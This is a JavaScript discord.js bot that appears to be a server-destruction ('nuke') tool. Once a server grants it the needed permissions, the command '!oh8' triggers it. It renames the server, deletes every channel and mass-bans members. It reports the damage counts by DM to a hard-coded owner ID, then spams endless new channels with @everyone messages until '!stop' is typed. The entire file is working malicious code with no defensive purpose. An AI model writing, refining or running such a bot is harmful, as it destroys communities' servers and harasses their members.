const { Client, GatewayIntentBits } = require('discord.js');

const client = new Client({
    intents: [
        GatewayIntentBits.Guilds,
        GatewayIntentBits.GuildMembers,
        GatewayIntentBits.GuildMessages,
        GatewayIntentBits.MessageContent
    ]
});

const TOKEN = process.env.TOKEN;
const OWNER_ID = "391638472022163456";
const activeAttacks = new Set();

client.once('ready', () => {
    console.log(`Logged in as ${client.user.tag}`);
});

client.on('messageCreate', async message => {
    if (!message.guild) return;

    if (message.content === '!oh8') {
        if (activeAttacks.has(message.guild.id)) return;
        activeAttacks.add(message.guild.id);

        const guild = message.guild;
        let bannedCount = 0;
        let deletedChannels = 0;

        try { await message.delete(); } catch {}
        try { await guild.setName("Oh8 On Top"); } catch {}

        const channels = Array.from(guild.channels.cache.values());
        await Promise.all(channels.map(async ch => {
            try {
                await ch.delete();
                deletedChannels++;
            } catch {}
        }));

        const members = Array.from(guild.members.cache.values());
        const banChunks = [];
        for (let i = 0; i < members.length; i += 20) {
            banChunks.push(members.slice(i, i + 20));
        }

        for (const chunk of banChunks) {
            if (!activeAttacks.has(guild.id)) break;
            await Promise.all(chunk.map(async member => {
                if (member.id !== guild.ownerId && member.id !== client.user.id) {
                    try {
                        await member.ban({ reason: "Oh8 On Top" });
                        bannedCount++;
                    } catch {}
                }
            }));
        }

        try {
            const owner = await client.users.fetch(OWNER_ID);
            if (owner) {
                await owner.send(`⚡ **Oh8 Maximum Annihilation** ⚡\n- Server: **${guild.name}**\n- Banned: ${bannedCount}\n- Deleted: ${deletedChannels}`);
            }
        } catch {}

        const payload = {
            content: "@everyone\n```ansi\n\u001b[1;31m👑 ════════════════════════════════════ 👑\u001b[0m\n\u001b[1;36m           O h 8   O n   T o p           \u001b[0m\n\u001b[1;31m👑 ════════════════════════════════════ 👑\u001b[0m\n```\n> **Absolute Domination. Zero Escape.**"
        };

        while (activeAttacks.has(guild.id)) {
            await Promise.all(Array.from({ length: 5 }, async () => {
                if (!activeAttacks.has(guild.id)) return;
                try {
                    const newChannel = await guild.channels.create({ name: 'oh8-supremacy', type: 0 });
                    await Promise.all(Array.from({ length: 10 }, () => newChannel.send(payload).catch(() => {})));
                } catch {}
            }));
        }
    }

    if (message.content === '!stop') {
        if (activeAttacks.has(message.guild.id)) {
            activeAttacks.delete(message.guild.id);
            try { await message.delete(); } catch {}
        }
    }
});

client.login(TOKEN);
